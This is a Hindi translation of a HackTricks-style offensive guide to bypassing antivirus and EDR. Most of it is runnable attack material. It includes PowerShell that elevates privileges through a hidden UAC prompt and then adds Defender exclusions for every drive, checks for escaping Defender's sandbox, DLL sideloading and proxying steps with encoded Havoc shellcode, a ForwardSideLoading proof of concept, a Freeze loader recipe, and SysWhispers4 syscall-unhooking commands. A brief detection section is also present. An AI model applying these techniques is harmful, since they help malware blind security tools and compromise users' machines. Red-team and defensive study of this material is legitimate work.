# <span class="translation-source-anchor" id="antivirus-av-bypass"></span>एंटीवायरस (AV) बाईपास

{{#include ../banners/hacktricks-training.md}}

**यह पृष्ठ मूल रूप से इनके द्वारा लिखा गया था** [**@m2rc_p**](https://twitter.com/m2rc_p)!

## <span class="translation-source-anchor" id="stop-defender"></span>डिफेंडर को रोकना

- [defendnot](https://github.com/es3n1n/defendnot): Windows Defender को काम करने से रोकने वाला एक टूल।
- [no-defender](https://github.com/es3n1n/no-defender): Windows Defender को किसी दूसरे AV की नकल करके काम करने से रोकने वाला एक टूल।
- [अगर आप एडमिन हैं, तो Defender को निष्क्रिय करें](basic-powershell-for-pentesters/README.md)

### <span class="translation-source-anchor" id="installer-style-uac-bait-before-tampering-with-defender"></span>Defender से छेड़छाड़ करने से पहले इंस्टॉलर-शैली का UAC झाँसा

गेम चीट्स का रूप धारण करने वाले सार्वजनिक लोडर अक्सर बिना हस्ताक्षर वाले Node.js/Nexe इंस्टॉलर के रूप में आते हैं, जो पहले **उपयोगकर्ता से उच्चतर अनुमतियाँ माँगते हैं** और उसके बाद ही Defender को निष्क्रिय करते हैं। प्रक्रिया सरल है:

1. `net session` से एडमिन संदर्भ की जाँच करें। यह कमांड तभी सफल होता है जब चलाने वाले के पास एडमिन अधिकार हों, इसलिए विफलता का अर्थ है कि लोडर सामान्य उपयोगकर्ता के रूप में चल रहा है।
2. मूल कमांड लाइन को बरकरार रखते हुए, अपेक्षित UAC सहमति संकेत दिखाने के लिए तुरंत `RunAs` वर्ब के साथ इसे दोबारा लॉन्च करें।

```powershell
if (-not (net session 2>$null)) {
    powershell -WindowStyle Hidden -Command "Start-Process cmd.exe -Verb RunAs -WindowStyle Hidden -ArgumentList '/c ""`<path_to_loader`>""'"
    exit
}
```

पीड़ित पहले से ही मानते हैं कि वे “क्रैक किया हुआ” सॉफ़्टवेयर इंस्टॉल कर रहे हैं, इसलिए वे आमतौर पर संकेत स्वीकार कर लेते हैं। इससे मैलवेयर को Defender की नीति बदलने के लिए ज़रूरी अधिकार मिल जाते हैं।<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="blanket-mppreference-exclusions-for-every-drive-letter"></span>हर ड्राइव अक्षर के लिए व्यापक `MpPreference` अपवाद

अधिक अधिकार मिलने के बाद, GachiLoader-शैली की शृंखलाएँ सेवा को पूरी तरह बंद करने के बजाय Defender के ब्लाइंड स्पॉट को अधिकतम करती हैं। लोडर पहले GUI वॉचडॉग को समाप्त करता है (`taskkill /F /IM SecHealthUI.exe`), फिर **बेहद व्यापक अपवाद** जोड़ता है, ताकि हर उपयोगकर्ता प्रोफ़ाइल, सिस्टम डायरेक्टरी और हटाई जा सकने वाली डिस्क को स्कैन न किया जा सके:

```powershell
$targets = @('C:\Users\', 'C:\ProgramData\', 'C:\Windows\')
Get-PSDrive -PSProvider FileSystem | ForEach-Object { $targets += $_.Root }
$targets | Sort-Object -Unique | ForEach-Object { Add-MpPreference -ExclusionPath $_ }
Add-MpPreference -ExclusionExtension '.sys'
```

मुख्य टिप्पणियाँ:

- यह लूप हर माउंटेड फ़ाइल सिस्टम (D:\, E:\, USB स्टिक आदि) पर चलता है, ताकि **डिस्क पर कहीं भी आगे चलकर छोड़े गए पेलोड को अनदेखा किया जाए**।
- `.sys` एक्सटेंशन का अपवाद भविष्य को ध्यान में रखकर जोड़ा गया है—हमलावर Defender को दोबारा छुए बिना बाद में बिना हस्ताक्षर वाले ड्राइवर लोड करने का विकल्प सुरक्षित रखते हैं।
- सभी बदलाव `HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions` के अंतर्गत किए जाते हैं, जिससे बाद के चरण पुष्टि कर सकते हैं कि अपवाद बने हुए हैं, या UAC को फिर से सक्रिय किए बिना उनका विस्तार कर सकते हैं।

चूँकि Defender की कोई सेवा बंद नहीं होती, सतही स्वास्थ्य-जाँचें यह रिपोर्ट करती रहती हैं कि “एंटीवायरस सक्रिय है”, भले ही रीयल-टाइम निरीक्षण उन रास्तों को कभी स्कैन न करे।<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="av-evasion-methodology"></span>**AV से बचने की कार्यप्रणाली**

फ़िलहाल, AV यह जाँचने के लिए अलग-अलग तरीके इस्तेमाल करते हैं कि कोई फ़ाइल दुर्भावनापूर्ण है या नहीं: स्थिर पहचान, गतिशील विश्लेषण और अधिक उन्नत EDR में व्यवहारगत विश्लेषण।

### <span class="translation-source-anchor" id="static-detection"></span>**स्थिर पहचान**

स्थिर पहचान में किसी बाइनरी या स्क्रिप्ट में ज्ञात दुर्भावनापूर्ण स्ट्रिंग या बाइट्स के क्रम को चिह्नित किया जाता है। साथ ही, फ़ाइल से ही जानकारी निकाली जाती है (जैसे फ़ाइल विवरण, कंपनी का नाम, डिजिटल हस्ताक्षर, आइकन, चेकसम आदि)। इसका मतलब है कि जाने-माने सार्वजनिक टूल इस्तेमाल करने पर आपके पकड़े जाने की संभावना अधिक हो सकती है, क्योंकि संभवतः उनका विश्लेषण करके उन्हें दुर्भावनापूर्ण के रूप में चिह्नित किया जा चुका है। इस तरह की पहचान से बचने के कुछ तरीके हैं:

- **एन्क्रिप्शन**

यदि आप बाइनरी को एन्क्रिप्ट करते हैं, तो AV के लिए आपके प्रोग्राम का पता लगाने का कोई तरीका नहीं होगा, लेकिन प्रोग्राम को डिक्रिप्ट करके मेमोरी में चलाने के लिए आपको किसी प्रकार के लोडर की आवश्यकता होगी।

- **छिपाव (Obfuscation)**

कभी-कभी AV से बच निकलने के लिए आपको बस अपनी बाइनरी या स्क्रिप्ट में कुछ स्ट्रिंग बदलने होते हैं, लेकिन आप क्या छिपाने की कोशिश कर रहे हैं, उसके आधार पर यह काम समय लेने वाला हो सकता है।

- **कस्टम टूलिंग**

यदि आप अपने टूल खुद विकसित करते हैं, तो कोई ज्ञात खराब सिग्नेचर नहीं होंगे, लेकिन इसमें बहुत समय और मेहनत लगती है।

> [!TIP]
> Windows Defender की स्थिर पहचान के विरुद्ध जाँच करने का एक अच्छा तरीका [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) है। यह मूलतः फ़ाइल को कई खंडों में बाँटता है और फिर Defender से हर खंड को अलग-अलग स्कैन करवाता है। इस तरह, यह आपको ठीक-ठीक बता सकता है कि आपकी बाइनरी में कौन-सी स्ट्रिंग या बाइट चिह्नित की गई हैं।

व्यावहारिक AV से बचाव के बारे में इस [YouTube प्लेलिस्ट](https://www.youtube.com/playlist?list=PLj05gPj8rk_pkb12mDe4PgYZ5qPxhGKGf) को देखने की मैं ज़ोरदार सलाह देता हूँ।

### <span class="translation-source-anchor" id="offline-pe-feature-tests-for-static-classifiers"></span>स्थिर क्लासिफ़ायर के लिए ऑफ़लाइन PE-फ़ीचर परीक्षण

पैक किए गए या एन्क्रिप्ट किए गए पेलोड बाइट, स्थिर क्लासिफ़ायर के लिए केवल एक इनपुट हैं। EMBER2024 आयात, निर्यात, सेक्शन, हेडर और Authenticode डेटा सहित PE फ़ीचर निकालता है।<sup>[[48]](#references)</sup> एक लोडर प्रयोग में, 141 सामान्य दिखने वाले आयात जोड़ने से EMBER2024 का दुर्भावनापूर्ण स्कोर 93% घट गया, जबकि मैलवेयर से जुड़े आयातों ने इसे बढ़ा दिया। यह उस मॉडल और उन नमूनों का परिणाम है, किसी विशिष्ट AV/EDR उत्पाद को भरोसेमंद ढंग से बायपास करने का तरीका नहीं।<sup>[[50]](#references)</sup>

अधिकृत लोडर परीक्षण के लिए, पेलोड और निष्पादन पथ को अपरिवर्तित रखें, हर वैरिएंट में केवल एक इच्छित बिल्ड वैरिएबल बदलें, और स्कोर की ऑफ़लाइन तुलना करें। परिणामी PE फ़ीचर की जाँच करें, क्योंकि बिल्ड में बदलाव एक से अधिक फ़ीचर समूहों को प्रभावित कर सकता है।<sup>[[49]](#references)[[50]](#references)</sup> इच्छित आयातों को IAT में बनाए रखने के लिए, चुने हुए Win32 API को ऐसे कोड से कॉल करें जिस तक पहुँचा जा सके। चयन में बदलाव करें और कॉल साइट को अलग-अलग बिल्ड में बाँटें; इसके बजाय कोई निश्चित छद्मावरण फ़ंक्शन न बनाएँ, जो स्वयं सिग्नेचर बन सकता है। प्रयोग में यह भी बताया गया कि वैध कोड साइनिंग, एक्सपोर्ट एंट्रीज़ और `.pdata` को बड़ा करने वाले अधिक फ़ंक्शन से स्कोर कम हुए; अवैध साइनिंग का प्रभाव मामूली था, और `.pdata` का प्रभाव भी छोटा था।<sup>[[50]](#references)</sup>

`thrember` पैकेज फ़ीचर निष्कर्षण और बेंचमार्क मॉडल उपलब्ध कराता है। इसे इंस्टॉल करने के बाद, मौजूदा `models` डायरेक्टरी के साथ `thrember.download_models("models")` का उपयोग करें, फिर इसकी पैरेंट डायरेक्टरी से स्कोरर चलाएँ: डाउनलोड हेल्पर मौजूदा कार्यशील डायरेक्टरी बदल देता है। PE क्लासिफ़ायर स्कैनिंग सेवा पर सबमिट किए बिना बिल्ड की किसी डायरेक्टरी का स्कोर निकाल सकता है:<sup>[[48]](#references)</sup>

```python
from pathlib import Path
import lightgbm as lgb
import thrember

model = lgb.Booster(model_file="models/EMBER2024_PE.model")
for sample in sorted(Path("builds").glob("*.exe")):
    print(sample, thrember.predict_sample(model, sample.read_bytes()))
```

तुलना के दौरान मॉडल और फ़ीचर-एक्सट्रैक्टर के संस्करण स्थिर रखें। कम ऑफ़लाइन स्कोर केवल यह दिखाता है कि बदली हुई बाइनरी पर यह क्लासिफ़ायर कैसी प्रतिक्रिया देता है; यह व्यवहार विश्लेषण, एम्युलेशन, या किसी विक्रेता के अलग मॉडल से बच निकलने का प्रमाण नहीं है।<sup>[[49]](#references)[[50]](#references)</sup> [वर्चुअलाइज़्ड पेलोड में प्रति-बिल्ड बहुरूपता और बाहरी बाइनरी का छद्मावरण](virtualized-payload-execution.md#camouflaging-the-outer-go-executable) के लिए, अलग निष्पादन मॉडल देखें।

### <span class="translation-source-anchor" id="dynamic-analysis"></span>**डायनेमिक विश्लेषण**

डायनेमिक विश्लेषण में AV आपके बाइनरी को सैंडबॉक्स में चलाता है और दुर्भावनापूर्ण गतिविधियों पर नज़र रखता है (जैसे, आपके ब्राउज़र के पासवर्ड डिक्रिप्ट करके पढ़ने की कोशिश करना, LSASS का मिनीडंप लेना आदि)। इस हिस्से के साथ काम करना थोड़ा मुश्किल हो सकता है, लेकिन सैंडबॉक्स से बचने के लिए आप ये कुछ चीज़ें कर सकते हैं।

- **चलाने से पहले प्रतीक्षा करें** इसके कार्यान्वयन के तरीके के आधार पर, यह AV के डायनेमिक विश्लेषण को बायपास करने का एक बेहतरीन तरीका हो सकता है। AV के पास फ़ाइलों को स्कैन करने के लिए बहुत कम समय होता है, ताकि उपयोगकर्ता के काम में बाधा न आए। इसलिए, लंबे समय तक स्लीप का उपयोग बाइनरी के विश्लेषण में रुकावट डाल सकता है। समस्या यह है कि कई AV सैंडबॉक्स, इसके कार्यान्वयन के तरीके के आधार पर, स्लीप को छोड़ सकते हैं।
- **मशीन के संसाधनों की जाँच** आम तौर पर सैंडबॉक्स में काम करने के लिए बहुत कम संसाधन होते हैं (जैसे, < 2GB RAM), क्योंकि इससे उपयोगकर्ता की मशीन धीमी हो सकती है। यहाँ आप काफ़ी रचनात्मक भी हो सकते हैं—उदाहरण के लिए, CPU का तापमान या पंखे की गति जाँचकर। सैंडबॉक्स में हर चीज़ लागू नहीं होगी।
- **मशीन-विशिष्ट जाँच** अगर आप ऐसे उपयोगकर्ता को लक्ष्य बनाना चाहते हैं जिसका वर्कस्टेशन "contoso.local" डोमेन से जुड़ा है, तो आप कंप्यूटर का डोमेन जाँचकर देख सकते हैं कि वह आपके निर्दिष्ट डोमेन से मेल खाता है या नहीं। अगर मेल नहीं खाता, तो आपका प्रोग्राम बाहर निकल सकता है।

पता चला है कि Microsoft Defender के सैंडबॉक्स कंप्यूटर का नाम HAL9TH है। इसलिए, डिटोनेशन से पहले आप अपने मैलवेयर में कंप्यूटर का नाम जाँच सकते हैं। अगर नाम HAL9TH से मेल खाता है, तो इसका मतलब है कि आप Defender के सैंडबॉक्स में हैं; ऐसे में आपका प्रोग्राम बाहर निकल सकता है।

<figure><img src="../images/image (209).png" alt=""><figcaption><p>स्रोत: <a href="https://youtu.be/StSLxFbVz0M?t=1439">https://youtu.be/StSLxFbVz0M?t=1439</a></p></figcaption></figure>

सैंडबॉक्स के विरुद्ध काम करने के लिए [@mgeeky](https://twitter.com/mariuszbit) की कुछ और बेहतरीन सलाह

<figure><img src="../images/image (248).png" alt=""><figcaption><p><a href="https://discord.com/servers/red-team-vx-community-1012733841229746240">Red Team VX Discord</a> #malware-dev चैनल</p></figcaption></figure>

जैसा कि हमने इस पोस्ट में पहले कहा है, **सार्वजनिक टूल** आखिरकार **पहचाने जाने लगेंगे**, इसलिए आपको खुद से एक सवाल पूछना चाहिए:

उदाहरण के लिए, अगर आप LSASS डंप करना चाहते हैं, तो **क्या आपको वाकई mimikatz का उपयोग करने की ज़रूरत है**? या फिर आप किसी ऐसे दूसरे प्रोजेक्ट का उपयोग कर सकते हैं जो कम जाना-पहचाना हो और LSASS का डंप भी लेता हो।

शायद दूसरा विकल्प ही सही है। उदाहरण के तौर पर mimikatz को लें—AV और EDR द्वारा सबसे ज़्यादा फ़्लैग किए जाने वाले मैलवेयर में से यह शायद एक है, या शायद सबसे ज़्यादा। यह प्रोजेक्ट अपने आप में बहुत शानदार है, लेकिन AV से बचने के लिए इसके साथ काम करना बेहद मुश्किल है। इसलिए, जो हासिल करना चाहते हैं उसके विकल्प तलाशें।

> [!TIP]
> बचाव के लिए अपने पेलोड में बदलाव करते समय, Defender में **स्वचालित सैंपल सबमिशन बंद करना** न भूलें। और कृपया, सच में, अगर आपका लक्ष्य लंबे समय तक बचाव हासिल करना है, तो **VIRUSTOTAL पर अपलोड बिल्कुल न करें**। अगर आप जाँचना चाहते हैं कि कोई खास AV आपके पेलोड को पहचानता है या नहीं, तो उसे VM पर इंस्टॉल करें, स्वचालित सैंपल सबमिशन बंद करने की कोशिश करें और परिणाम से संतुष्ट होने तक वहीं उसका परीक्षण करें।

## <span class="translation-source-anchor" id="exes-vs-dlls"></span>EXE बनाम DLL

जब भी संभव हो, बचाव के लिए हमेशा **DLL का उपयोग प्राथमिकता से करें**। मेरे अनुभव में, DLL फ़ाइलें आम तौर पर **काफ़ी कम पहचानी जाती हैं** और उनका विश्लेषण भी कम होता है। इसलिए, कुछ मामलों में पहचान से बचने के लिए यह एक बहुत आसान तरकीब है (बेशक, अगर आपके पेलोड को DLL के रूप में चलाने का कोई तरीका हो)।

जैसा कि हम इस चित्र में देख सकते हैं, Havoc के DLL पेलोड की antiscan.me पर पहचान दर 4/26 है, जबकि EXE पेलोड की पहचान दर 7/26 है।

<figure><img src="../images/image (1130).png" alt=""><figcaption><p>antiscan.me पर सामान्य Havoc EXE पेलोड बनाम सामान्य Havoc DLL की तुलना</p></figcaption></figure>

अब हम DLL फ़ाइलों के साथ इस्तेमाल की जा सकने वाली कुछ तरकीबें दिखाएँगे, जिनसे आप कहीं अधिक छिपकर काम कर सकते हैं।

## <span class="translation-source-anchor" id="dll-sideloading--proxying"></span>DLL साइडलोडिंग और प्रॉक्सीइंग

**DLL साइडलोडिंग** लोडर द्वारा उपयोग किए जाने वाले DLL खोज क्रम का लाभ उठाती है। इसके लिए पीड़ित एप्लिकेशन और दुर्भावनापूर्ण पेलोड को एक साथ रखा जाता है।

आप [Siofra](https://github.com/Cybereason/siofra) और निम्नलिखित PowerShell स्क्रिप्ट का उपयोग करके DLL साइडलोडिंग के प्रति संवेदनशील प्रोग्राम ढूँढ़ सकते हैं:

```bash
Get-ChildItem -Path "C:\Program Files\" -Filter *.exe -Recurse -File -Name| ForEach-Object {
    $binarytoCheck = "C:\Program Files\" + $_
    C:\Users\user\Desktop\Siofra64.exe --mode file-scan --enum-dependency --dll-hijack -f $binarytoCheck
}
```

यह कमांड "C:\Program Files\\" के अंदर DLL hijacking के प्रति संवेदनशील प्रोग्रामों और उन DLL फ़ाइलों की सूची दिखाएगा जिन्हें वे लोड करने की कोशिश करते हैं।

मैं आपको **खुद DLL Hijackable/Sideloadable प्रोग्रामों को खोजने** की पुरज़ोर सलाह देता हूँ। सही तरीके से की जाए तो यह तकनीक काफ़ी छिपी रहती है, लेकिन सार्वजनिक रूप से ज्ञात DLL Sideloadable प्रोग्रामों का उपयोग करने पर आप आसानी से पकड़े जा सकते हैं।

किसी प्रोग्राम द्वारा लोड किए जाने की अपेक्षा वाले नाम से दुर्भावनापूर्ण DLL रखने भर से आपका payload लोड नहीं होगा, क्योंकि प्रोग्राम उस DLL के अंदर कुछ विशिष्ट फ़ंक्शन की अपेक्षा करता है। इस समस्या को ठीक करने के लिए, हम **DLL Proxying/Forwarding** नाम की एक और तकनीक का उपयोग करेंगे।

**DLL Proxying** प्रोग्राम द्वारा की गई कॉल को proxy (और दुर्भावनापूर्ण) DLL से मूल DLL तक पहुँचाता है। इससे प्रोग्राम की कार्यक्षमता बनी रहती है और आपके payload का निष्पादन संभालना संभव होता है।

मैं [SharpDLLProxy](https://github.com/Flangvik/SharpDllProxy) प्रोजेक्ट का उपयोग करूँगा, जिसे [@flangvik](https://twitter.com/Flangvik/) ने बनाया है।

मैंने ये चरण अपनाए:

```
1. Find an application vulnerable to DLL Sideloading (siofra or using Process Hacker)
2. Generate some shellcode (I used Havoc C2)
3. (Optional) Encode your shellcode using Shikata Ga Nai (https://github.com/EgeBalci/sgn)
4. Use SharpDLLProxy to create the proxy dll (.\SharpDllProxy.exe --dll .\mimeTools.dll --payload .\demon.bin)
```

आख़िरी कमांड से हमें 2 फ़ाइलें मिलेंगी: एक DLL स्रोत कोड टेम्पलेट और मूल DLL का नाम बदलकर बनाई गई फ़ाइल।

<figure><img src="../images/sharpdllproxy.gif" alt=""><figcaption></figcaption></figure>

```
5. Create a new visual studio project (C++ DLL), paste the code generated by SharpDLLProxy (Under output_dllname/dllname_pragma.c) and compile. Now you should have a proxy dll which will load the shellcode you've specified and also forward any calls to the original DLL.
```

ये नतीजे हैं:

<figure><img src="../images/dll_sideloading_demo.gif" alt=""><figcaption></figcaption></figure>

हमारे shellcode ([SGN](https://github.com/EgeBalci/sgn) से एन्कोड किया गया) और proxy DLL, दोनों की [antiscan.me](https://antiscan.me) पर 0/26 डिटेक्शन दर है।! मैं इसे सफल कहूँगा।

<figure><img src="../images/image (193).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> मैं आपको [S3cur3Th1sSh1t की Twitch VOD](https://www.twitch.tv/videos/1644171543) देखने की **पुरज़ोर सलाह** देता हूँ, जिसमें DLL Sideloading के बारे में बताया गया है। साथ ही, हमने जिस विषय पर चर्चा की है उसे और विस्तार से समझने के लिए [ippsec का वीडियो](https://www.youtube.com/watch?v=3eROsG_WNpE) भी देखें।

### <span class="translation-source-anchor" id="abusing-forwarded-exports-forwardsideloading"></span>फ़ॉरवर्ड किए गए एक्सपोर्ट का दुरुपयोग (ForwardSideLoading)

Windows PE मॉड्यूल ऐसे फ़ंक्शन एक्सपोर्ट कर सकते हैं जो वास्तव में "forwarder" होते हैं: कोड की ओर संकेत करने के बजाय, एक्सपोर्ट एंट्री में `TargetDll.TargetFunc` के रूप में एक ASCII स्ट्रिंग होती है। जब कोई कॉलर एक्सपोर्ट को हल करता है, तो Windows लोडर यह करेगा:

- अगर `TargetDll` पहले से लोड न हो, तो उसे लोड करेगा
- उससे `TargetFunc` को हल करेगा

समझने के लिए मुख्य व्यवहार:
- अगर `TargetDll` एक KnownDLL है, तो उसे सुरक्षित KnownDLLs नेमस्पेस से लिया जाता है (जैसे, ntdll, kernelbase, ole32)।<sup>[[15]](#references)</sup>
- अगर `TargetDll` KnownDLL नहीं है, तो सामान्य DLL खोज क्रम का उपयोग होता है, जिसमें वह मॉड्यूल डायरेक्टरी भी शामिल है जो फ़ॉरवर्ड रिज़ॉल्यूशन कर रहा है।

इससे अप्रत्यक्ष sideloading का एक तरीका संभव होता है: ऐसी हस्ताक्षरित DLL खोजें जो किसी फ़ंक्शन को ऐसे मॉड्यूल नाम पर फ़ॉरवर्ड करती हो जो KnownDLL न हो, फिर उस हस्ताक्षरित DLL के साथ ही हमलावर के नियंत्रण वाली DLL रखें, जिसका नाम फ़ॉरवर्ड किए गए लक्ष्य मॉड्यूल के नाम से बिल्कुल मेल खाता हो। जब फ़ॉरवर्ड किए गए एक्सपोर्ट को कॉल किया जाता है, तो लोडर फ़ॉरवर्ड को हल करके उसी डायरेक्टरी से आपकी DLL लोड करता है और आपका DllMain निष्पादित करता है।<sup>[[13]](#references)</sup>

Windows 11 पर देखा गया उदाहरण:

```
keyiso.dll KeyIsoSetAuditingInterface -> NCRYPTPROV.SetAuditingInterface
```

`NCRYPTPROV.dll` KnownDLL नहीं है, इसलिए इसे सामान्य खोज क्रम के ज़रिए हल किया जाता है।

PoC (कॉपी-पेस्ट):
1) हस्ताक्षरित सिस्टम DLL को लिखने योग्य फ़ोल्डर में कॉपी करें
```
copy C:\Windows\System32\keyiso.dll C:\test\
```
2) उसी फ़ोल्डर में एक दुर्भावनापूर्ण `NCRYPTPROV.dll` रखें। कोड निष्पादन पाने के लिए एक न्यूनतम DllMain पर्याप्त है; DllMain को ट्रिगर करने के लिए आपको फ़ॉरवर्ड किए गए फ़ंक्शन को लागू करने की ज़रूरत नहीं है।
```c
// x64: x86_64-w64-mingw32-gcc -shared -o NCRYPTPROV.dll ncryptprov.c
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE hinst, DWORD reason, LPVOID reserved){
    if (reason == DLL_PROCESS_ATTACH){
        HANDLE h = CreateFileA("C\\\\test\\\\DLLMain_64_DLL_PROCESS_ATTACH.txt", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if(h!=INVALID_HANDLE_VALUE){ const char *m = "hello"; DWORD w; WriteFile(h,m,5,&w,NULL); CloseHandle(h);}        
    }
    return TRUE;
}
```
3) हस्ताक्षरित LOLBin से फ़ॉरवर्ड ट्रिगर करें:
```
rundll32.exe C:\test\keyiso.dll, KeyIsoSetAuditingInterface
```

देखा गया व्यवहार:
- rundll32 (हस्ताक्षरित) साइड-बाय-साइड `keyiso.dll` (हस्ताक्षरित) लोड करता है
- `KeyIsoSetAuditingInterface` को हल करते समय, लोडर फ़ॉरवर्ड का अनुसरण करके `NCRYPTPROV.SetAuditingInterface` तक पहुँचता है
- इसके बाद लोडर `C:\test` से `NCRYPTPROV.dll` लोड करता है और उसका `DllMain` निष्पादित करता है
- यदि `SetAuditingInterface` लागू नहीं है, तो "missing API" त्रुटि तब तक नहीं मिलेगी, जब तक `DllMain` पहले ही चल न चुका हो

जाँच के सुझाव:
- ऐसे फ़ॉरवर्ड किए गए एक्सपोर्ट पर ध्यान दें जिनका लक्ष्य मॉड्यूल KnownDLL न हो। KnownDLLs यहाँ सूचीबद्ध हैं: `HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs`।
- आप ऐसे टूल का उपयोग करके फ़ॉरवर्ड किए गए एक्सपोर्ट की गणना कर सकते हैं:
```
dumpbin /exports C:\Windows\System32\keyiso.dll
# forwarders appear with a forwarder string e.g., NCRYPTPROV.SetAuditingInterface
```
- उम्मीदवार खोजने के लिए Windows 11 फ़ॉरवर्डर इन्वेंटरी देखें: https://hexacorn.com/d/apis_fwd.txt<sup>[[14]](#references)</sup>

पहचान/बचाव के उपाय:
- ऐसे LOLBins (उदा., rundll32.exe) पर नज़र रखें जो गैर-सिस्टम पथों से हस्ताक्षरित DLL लोड करते हैं, और फिर उसी डायरेक्टरी से समान बेस नाम वाले गैर-KnownDLL लोड करते हैं
- इस तरह की प्रोसेस/मॉड्यूल श्रृंखलाओं पर अलर्ट करें: `rundll32.exe` → गैर-सिस्टम `keyiso.dll` → उपयोगकर्ता द्वारा लिखे जा सकने वाले पथों के अंतर्गत `NCRYPTPROV.dll`
- कोड इंटीग्रिटी नीतियाँ (WDAC/AppLocker) लागू करें और एप्लिकेशन डायरेक्टरी में लिखने+निष्पादित करने पर रोक लगाएँ

## <span class="translation-source-anchor" id="freeze"></span>[**रोकें**](https://github.com/optiv/Freeze)

`Freeze is a payload toolkit for bypassing EDRs using suspended processes, direct syscalls, and alternative execution methods`

आप अपने शेलकोड को गुप्त तरीके से लोड और निष्पादित करने के लिए Freeze का उपयोग कर सकते हैं।

```
Git clone the Freeze repo and build it (git clone https://github.com/optiv/Freeze.git && cd Freeze && go build Freeze.go)
1. Generate some shellcode, in this case I used Havoc C2.
2. ./Freeze -I demon.bin -encrypt -O demon.exe
3. Profit, no alerts from defender
```

<figure><img src="../images/freeze_demo_hacktricks.gif" alt=""><figcaption></figcaption></figure>

> [!TIP]
> बचाव से बचना बिल्ली और चूहे का खेल है—आज जो काम करता है, कल उसका पता लगाया जा सकता है। इसलिए कभी भी केवल एक टूल पर निर्भर न रहें; यदि संभव हो, तो कई बचाव-तकनीकों को जोड़ने की कोशिश करें।

## <span class="translation-source-anchor" id="directindirect-syscalls--ssn-resolution-syswhispers4"></span>डायरेक्ट/इनडायरेक्ट Syscalls और SSN रिज़ॉल्यूशन (SysWhispers4)

EDR अक्सर `ntdll.dll` syscall stubs पर **यूज़र-मोड inline hooks** लगाते हैं। उन हुक्स को बायपास करने के लिए, आप ऐसे **डायरेक्ट** या **इनडायरेक्ट** सिस्टम कॉल स्टब जनरेट कर सकते हैं जो सही **SSN** (सिस्टम सेवा संख्या) लोड करें और हुक किए गए एक्सपोर्ट एंट्री पॉइंट को निष्पादित किए बिना कर्नेल मोड में जाएँ।<sup>[[32]](#references)</sup>

**आह्वान के विकल्प:**
- **डायरेक्ट (एम्बेडेड)**: जनरेट किए गए stub में `syscall`/`sysenter`/`SVC #0` निर्देश उत्सर्जित करें (`ntdll` export को हिट किए बिना)।
- **इनडायरेक्ट**: `ntdll` के भीतर किसी मौजूदा `syscall` gadget पर jump करें, ताकि कर्नेल ट्रांज़िशन `ntdll` से शुरू होता हुआ दिखाई दे (अनुमान-आधारित पहचान से बचने के लिए उपयोगी); **रैंडमाइज़्ड इनडायरेक्ट** हर कॉल पर पूल से एक gadget चुनता है।
- **Egg-hunt**: डिस्क पर स्थिर `0F 05` opcode sequence एम्बेड करने से बचें; रनटाइम पर syscall sequence का पता लगाएँ।

**हुक-प्रतिरोधी SSN समाधान रणनीतियाँ:**
- **FreshyCalls (VA sort)**: स्टब बाइट्स पढ़ने के बजाय सिस्टम कॉल स्टब्स को वर्चुअल एड्रेस के अनुसार क्रमबद्ध करके SSN का अनुमान लगाएँ।
- **SyscallsFromDisk**: एक साफ़ `\KnownDlls\ntdll.dll` मैप करें, उसके `.text` से SSN पढ़ें, फिर उसे अनमैप करें (मेमोरी में मौजूद सभी हुक बायपास होते हैं)।
- **RecycledGate**: जब स्टब साफ़ हो, तो VA-क्रमबद्ध SSN अनुमान को opcode सत्यापन के साथ मिलाएँ; हुक होने पर VA अनुमान पर लौटें।
- **HW Breakpoint**: `syscall` निर्देश पर DR0 सेट करें और रनटाइम पर `EAX` से SSN कैप्चर करने के लिए VEH का उपयोग करें—हुक की गई बाइट्स को पार्स किए बिना।

SysWhispers4 के उपयोग का उदाहरण:
```bash
# Indirect syscalls + hook-resistant resolution
python syswhispers.py --preset injection --method indirect --resolve recycled

# Resolve SSNs from a clean on-disk ntdll
python syswhispers.py --preset injection --method indirect --resolve from_disk --unhook-ntdll

# Hardware breakpoint SSN extraction
python syswhispers.py --functions NtAllocateVirtualMemory,NtCreateThreadEx --resolve hw_breakpoint
```

SSN के लिए साफ़ x64 `ntdll` syscall एक्सपोर्ट पार्स करते समय, `4C 8B D1 B8` (`mov r10, rcx; mov eax, imm32`) और उससे पहले `F3 0F 1E FA` (`endbr64`) वाला समान क्रम—दोनों स्वीकार करें। बाद वाला CET-प्रीफ़िक्स्ड स्टब है: ऐसा पार्सर जो मानता है कि SSN हमेशा एक ही निश्चित ऑफ़सेट पर होता है, उसे पहचान नहीं पाएगा। यदि इनडायरेक्ट-सिस्कॉल इनिशियलाइज़ेशन विफल हो जाता है और लोडर `GetProcAddress` पर वापस लौटता है, तो उन एक्सपोर्ट के ज़रिए की गई कॉल फिर से यूज़र-मोड हुक का सामना कर सकती हैं।<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="alternate-syscall-exports-in-tprtdlldll"></span>`tprtdll.dll` में वैकल्पिक syscall एक्सपोर्ट

प्रोजेक्ट के अनुसार, `tprtdll.dll` Microsoft द्वारा हस्ताक्षरित DLL है और Windows 11 बिल्ड 26100 तथा उसके बाद के संस्करणों में `C:\Windows\System32\` में मौजूद है। इसके कोड एड्रेस `ntdll.dll` से अलग हैं, इसलिए केवल `ntdll` syscall एंट्रीपॉइंट को पैच करने वाला हुक इसके संबंधित `tprtdll` स्टब को पैच नहीं करता। ऊपर बताई गई SSN-समाधान विधियों के विपरीत, यह तरीका `tprtdll.dll` लोड करता है और उपलब्ध `Nt*` या `Zw*` एक्सपोर्ट को सीधे `GetProcAddress` के ज़रिए कॉल करता है। जाँचें कि DLL और ज़रूरी एक्सपोर्ट मौजूद हैं, और उपयुक्त NT फ़ंक्शन प्रोटोटाइप का उपयोग करें।<sup>[[55]](#references)</sup>

